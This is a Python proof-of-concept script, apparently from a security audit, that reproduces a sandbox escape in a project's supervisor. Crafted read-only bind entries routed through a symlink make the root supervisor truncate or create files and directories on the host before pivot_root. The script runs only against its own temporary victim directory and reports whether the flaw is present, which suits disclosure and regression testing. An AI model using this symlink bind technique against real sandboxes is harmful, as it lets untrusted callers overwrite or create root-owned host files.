"""H1: sandbox-mode ro_binds dst resolved through a symlink inside an earlier caller-chosen bind source
lets the root supervisor create/truncate host files and create host directories BEFORE pivot_root.
Usage (as root, or the runner identity with the repo's sudo rules): python3 -I h1_bind_symlink_escape.py <repo>"""
import json, os, secrets, shutil, subprocess, sys
repo = sys.argv[1]
W = os.path.dirname(os.path.abspath(__file__))
atk, victim = os.path.join(W, "h1_atk"), os.path.join(W, "h1_victim")
for d in (atk, victim):
    shutil.rmtree(d, ignore_errors=True)
os.makedirs(atk); os.makedirs(victim, mode=0o700)
os.chmod(victim, 0o700)
with open(os.path.join(victim, "target"), "w") as fh:
    fh.write("ORIGINAL-CONTENT\n")
os.symlink(victim, os.path.join(atk, "esc"))
tok = secrets.token_hex(16)
py = sys.executable
out = subprocess.run([py, "-I", f"{repo}/core/run_isolation.py", "--lease", "1", tok], capture_output=True, text=True)
uid = json.loads(out.stdout)[0]
rc = subprocess.run([py, "-I", f"{repo}/core/run_isolation.py", "--consume", str(uid), tok]).returncode
assert rc == 0, rc
sys.path.insert(0, f"{repo}/core")
import worker_sandbox as ws
cfg = ws.build_config(run_token=secrets.token_hex(8), uid=uid, stage_dir="/tmp", binds=[],
                      argv_tail=["-c", "print('worker ran')"], timeout=10, lease_token=tok)
cfg["ro_binds"] += [[atk, "/a"], ["/dev/null", "/a/esc/target"], ["/dev/null", "/a/esc/created_by_root"],
                    [atk, "/a/esc/newdir/sub"]]
p = subprocess.run([py, "-I", f"{repo}/core/sandbox_supervisor.py", json.dumps(cfg)], capture_output=True, text=True)
print("supervisor rc", p.returncode, "stdout", p.stdout.strip())
print("status", p.stderr.strip()[-400:])
t = os.path.join(victim, "target")
res = {"target_size": os.path.getsize(t), "target_content": open(t).read(),
       "created_by_root": os.path.exists(os.path.join(victim, "created_by_root")),
       "created_owner": os.stat(os.path.join(victim, "created_by_root")).st_uid if os.path.exists(os.path.join(victim, "created_by_root")) else None,
       "newdir": os.path.isdir(os.path.join(victim, "newdir", "sub"))}
print(json.dumps(res))
shutil.rmtree(atk); shutil.rmtree(victim)
vulnerable = res["target_size"] == 0 or res["created_by_root"] or res["newdir"]
print("VULNERABLE" if vulnerable else "NOT-REPRODUCED")
sys.exit(1 if vulnerable else 0)
